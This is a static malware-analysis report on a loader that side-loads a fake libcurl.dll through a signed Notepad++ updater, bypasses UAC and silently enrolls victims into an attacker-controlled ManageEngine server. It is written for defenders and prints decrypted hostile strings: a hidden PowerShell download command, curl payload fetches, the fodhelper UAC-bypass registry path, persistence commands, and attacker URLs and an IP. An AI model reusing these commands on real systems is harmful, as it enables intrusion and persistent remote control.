# Technical analysis — UEMS-themed staged loader

## TL;DR

A ZIP masquerading as a PDF carries a VHD (Mark-of-the-Web bypass). The VHD holds
a signed Notepad++ updater (`GUP.exe`) that DLL-side-loads a malicious
`libcurl.dll` (internal name `libcurl_1266.dll`, only 6 exports). The DLL
self-elevates (UAC spam + fodhelper/cmstp bypass), installs a fake root CA, and
silently installs the **genuine, Zoho-signed ManageEngine Endpoint Central (UEMS)
agent**, enrolling the victim into the **attacker's** management server. A
legitimate RMM becomes the backdoor. Stage-1 only loads, elevates, persists, and
installs; it does not steal credentials and has no process injection.

All operational strings in the DLL are **RC4-encrypted** with a key generated from
a single seed byte. The full algorithm was reconstructed and every string
decrypted — see [Static string decryption](#static-string-decryption) and
[`tools/rc4_strings.py`](tools/rc4_strings.py).

## Investigation methodology

What was actually done, in order, all static (nothing executed):

1. **Triage the attachment.** `file`/`7z l` on `PDF_UNOUGU_*.zip` → it is a ZIP,
   not a PDF, and it contains a single `.vhd` (a disk image). ZIP→VHD is a known
   Mark-of-the-Web bypass: files extracted from a mounted VHD do not inherit the
   downloaded taint, so SmartScreen does not warn.
2. **Carve the VHD.** `7z l`/`7z e` reads the NTFS inside the VHD without mounting
   or executing. Two notable files appear: `GUP.exe` (visible) and `libcurl.dll`
   (hidden + system). A signed EXE next to a hidden DLL of a well-known library
   name = classic **DLL side-loading** pair.
3. **Confirm the EXE is clean, the DLL is not.** `GUP.exe` is the signed Notepad++
   "Generic Updater". It imports `libcurl.dll` and calls into it — so whatever the
   DLL exports runs inside a trusted, signed process.
4. **Diff the DLL's exports against real libcurl.** Real `libcurl.dll` exports
   hundreds of `curl_*` functions. This one exports **6**, including two names that
   do not exist in libcurl: `Run` and `RunElevated` (parse with `objdump -p` or a
   PE export reader). The four `curl_easy_*` exports are stubs that only exist so
   `GUP.exe` loads the DLL without error.
5. **Decompile the entry exports.** `Run` immediately calls a helper with a small
   buffer and a length, then a main routine. The helper is a string decryptor.
6. **Identify the string crypto.** The decryptor XORs the ciphertext with a
   keystream produced by a second routine. That routine initialises a 256-byte
   state to the identity, runs a key-scheduling swap loop, then a
   pseudo-random-generation swap loop — **textbook RC4**. The key is not a stored
   string; it is expanded from a single seed byte `0xB1`.
7. **Reconstruct and verify.** RC4 + the key expansion were re-implemented in
   Python. The first blob decrypts to `run_called` — a clean, meaningful string —
   confirming the reconstruction. Because the keystream is re-initialised on every
   call, the same keystream decrypts every string, so the whole string table was
   dumped at once.
8. **Reconstruct behaviour from the decrypted strings** (command lines, paths,
   registry keys, LOLBins) and from the Windows APIs the DLL imports.

## Kill chain

```
Hijacked business chat account (account takeover)
  -> fake payment receipt + "open the file on your computer"
  -> PDF_UNOUGU_*.zip  (fake PDF)
     -> *.vhd  (MOTW bypass, mounts as a drive)
        -> GUP.exe (signed Notepad++ updater)
           -> side-loads libcurl.dll (fake, 6 exports, RC4 strings)
              -> export Run:         decrypt strings, check admin, self-elevate
              -> export RunElevated: beacon + download + install + persist
                 - beacon  https://ccc.kkkog.com/beacon/beacon.php?...&os=win&lang=en
                 - download https://www.kkkkwb.com/y.zip  (stage-2)
                 - install fake root CA (ManageEngineCA)
                 - msiexec /qn install UEMSAgent.msi  (genuine ME agent)
                 - enroll into 43.224.224.26:10087  (attacker's ME server)
                 - persist: Run key "KritaUpdater" + task "\Microsoft\Krita"
```

## Stage 1 — `libcurl.dll` (DLL side-loading)

Image base `0x24b130000`, internal name `libcurl_1266.dll`. Exports (exactly 6):

| Export | RVA | Purpose |
|---|---|---|
| `curl_easy_init` / `curl_easy_setopt` / `curl_easy_perform` / `curl_easy_cleanup` | 0x5250–0x5280 | Stubs — camouflage so `GUP.exe` loads it |
| `Run` | 0x5290 | Decrypt strings, admin check, self-elevation |
| `RunElevated` | 0x52c0 | Beacon, download, install, persist (as admin) |

### Static string decryption

`Run` (at `0x24b135290`) decompiles to:

```c
void Run(void) {
    FUN_24b1312c0(&DAT_24b1372a0, 0xb);  // decrypt an 11-byte string
    FUN_24b1314f0();
    FUN_24b1344e0();                     // main logic
}
```

The decryptor `FUN_24b1312c0(cipher, len)` XORs the ciphertext with a keystream:

```c
void FUN_24b1312c0(byte *cipher, uint len) {
    byte ks[520];
    FUN_24b1310b0(ks, len);              // fill ks with `len` keystream bytes
    for (i = 0; i < len; i++)
        OUT[i] = cipher[i] ^ ks[i];      // OUT = &DAT_24b139020 (fixed buffer)
}
```

`FUN_24b1310b0(out, len)` is **RC4**:

- **Key expansion** (16-byte key from seed `0xB1`):
  `k[0]=0xB1; k[1..3]=0;` then for `i` in `0..11`:
  `c = (k[i] + 0x5D + c*0x83) & 0xFF; k[i+4] = c;`
  → key = `b1 00 00 00 0e 87 72 b3 04 f0 9f 6d 28 c5 cb ab`.
- **KSA:** `S[i]=i`; `j = (j + S[i] + key[i % 16]) & 0xFF; swap(S[i],S[j])`.
- **PRGA:** standard `i/j` swap loop; output `S[(S[i]+S[j]) & 0xFF]`.

The keystream is regenerated from position 0 on every call, so every string is
XORed against the **same** keystream — a crib-draggable weakness, and the reason
one key dumps the whole table. Verification: blob at `DAT_24b1372a0`
(`23 c7 cf 25 7c 4b 07 a3 00 2e 8e`) ⊕ keystream = `run_called`. Operational
strings are stored UTF-16LE; log markers are ASCII.

### Decrypted strings

**Logging / markers:** `run_called`, `dll_loaded`, `uems_e_`, `uems_p_`,
`uems_i_`, `\steps.log`, `\Agentinstalllog.txt`.

**Self-elevation (export `Run`):**
- `rundll32.exe "<dll>",RunElevated` / `",Run` — re-launch elevated.
- UAC bypass via `\fodhelper.exe` + `Software\Classes\ms-settings\shell\open\command`
  + `DelegateExecute`, and `\cmstp.exe` — elevation without a prompt.
- `C:\Windows\System32\notepad.exe` (decoy / sideload host).
- Candidate side-load DLL names: `\dbghelp.dll`, `\winmm.dll`, `\version.dll`.

**Download (export `RunElevated`):**
- `\WindowsPowerShell\v1.0\powershell.exe`
  `-NoProfile -NonInteractive -WindowStyle Hidden -Command "$b=(New-Object Net.WebClient).DownloadData('<url>');[Convert]::ToBase64String($b)"`
- `curl` flags: `-k -s -o nul "<url>"`, `-k -L -s "<url>"`, `-k -L -s -o "<file>" "<url>"`
  (`-k` ignores TLS validation, `-L` follows redirects).

**Install genuine ManageEngine agent + fake root CA:**
- `\UEMSAgent.msi`, `\UEMSAgent.mst" ENABLESILENT=yes REBOOT=ReallySuppress INSTALLSOURCE=Manual SERVER_ROOT_CRT="`
- `\DMRootCA.crt" /lv "`, `\DMRootCA-Server.crt" DS_ROOT_CRT="` (installs the
  attacker's root CA so the victim trusts the attacker's server).

**Persistence:**
- `%APPDATA%\krita.dat` — payload, disguised as a Krita file.
- `reg.exe add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v KritaUpdater /t REG_SZ /d "<cmd>" /f`
- `schtasks.exe /Create /F /TN "\Microsoft\Krita" /TR "<cmd>" /SC ONLOGON /RL HIGHEST`

### Capabilities (present / absent)

- **Present:** `CreatePipe` + `CreateProcessW` + `ReadFile` to run and capture
  child processes (`rundll32.exe`, `curl.exe`, `msiexec.exe`, `schtasks.exe`,
  `reg.exe`, `powershell.exe`). Recon = `GetComputerNameA` only.
- **Absent:** no `VirtualAllocEx` / `WriteProcessMemory` / `CreateRemoteThread`
  (no process injection); no credential-access APIs.

## Stage 2 — `y.zip`

A **genuine ManageEngine Endpoint Central agent**, unmodified:

| File | Notes |
|---|---|
| `UEMSAgent.msi` (~63 MB) | Genuine agent, **signed by Zoho**, not tampered |
| `setup.bat` | Vendor installer script |
| `UEMSAgent.mst` | MSI transform |
| `DMRootCA.crt`, `DMRootCA-Server.crt` | Attacker's self-signed root CAs |
| `DCAgentServerInfo.json` | Enrollment config → attacker's server |

**The trick:** the operator runs their own ManageEngine Endpoint Central server and
enrolls victims into it. With the fake root CA installed, the victim's agent trusts
that server, giving the operator full RMM control — deploy any `.exe`/`.msi`, run
commands — persistent because the agent runs as a Windows service. Legitimate
signed software becomes the backdoor.

## Certificates

- `CN=ManageEngineCA`, `O=Zoho Corporation` — self-signed, created 2026-12-06,
  expires 2051 (spoofs the Zoho/ManageEngine PKI).
- `CN=ManageEngineCA-DS-CA` — SHA-256 `8E1C7DFF3457527A39D85086FF53C306EC3981C205395350…`

## Infrastructure

- `43.224.224.26` TCP **10087** (HTTPS) — attacker's ManageEngine management
  server, hostname `hk2-10118d` (`hk2` ~ Hong Kong region).
- `ccc.kkkog.com` — beacon. `www.kkkkwb.com` / `kkkkwb.com` — stage-2 host.

## Host artifacts

- Dropped: `%APPDATA%\krita.dat`, `UEMSAgent.msi`, `UEMSAgent.mst`,
  `DMRootCA.crt`, `DMRootCA-Server.crt`, `steps.log`, `Agentinstalllog.txt`.
- Run key value `KritaUpdater`; scheduled task `\Microsoft\Krita`.
- Spawned: `rundll32.exe`, `curl.exe`, `msiexec.exe`, `schtasks.exe`, `reg.exe`,
  `powershell.exe`.

## Reversing reference

| Item | Value |
|---|---|
| Image base | `0x24b130000` |
| `Run` / `RunElevated` | `0x24b135290` / `0x24b1352c0` |
| String XOR decryptor | `FUN_24b1312c0` |
| RC4 keystream generator | `FUN_24b1310b0` |
| Main logic | `FUN_24b1344e0`, `FUN_24b132430` |
| Encrypted string table | `0x24b1372a0` (decrypt buffer `0x24b139020`) |
| RC4 key | `b1 00 00 00 0e 87 72 b3 04 f0 9f 6d 28 c5 cb ab` (seed `0xB1`) |
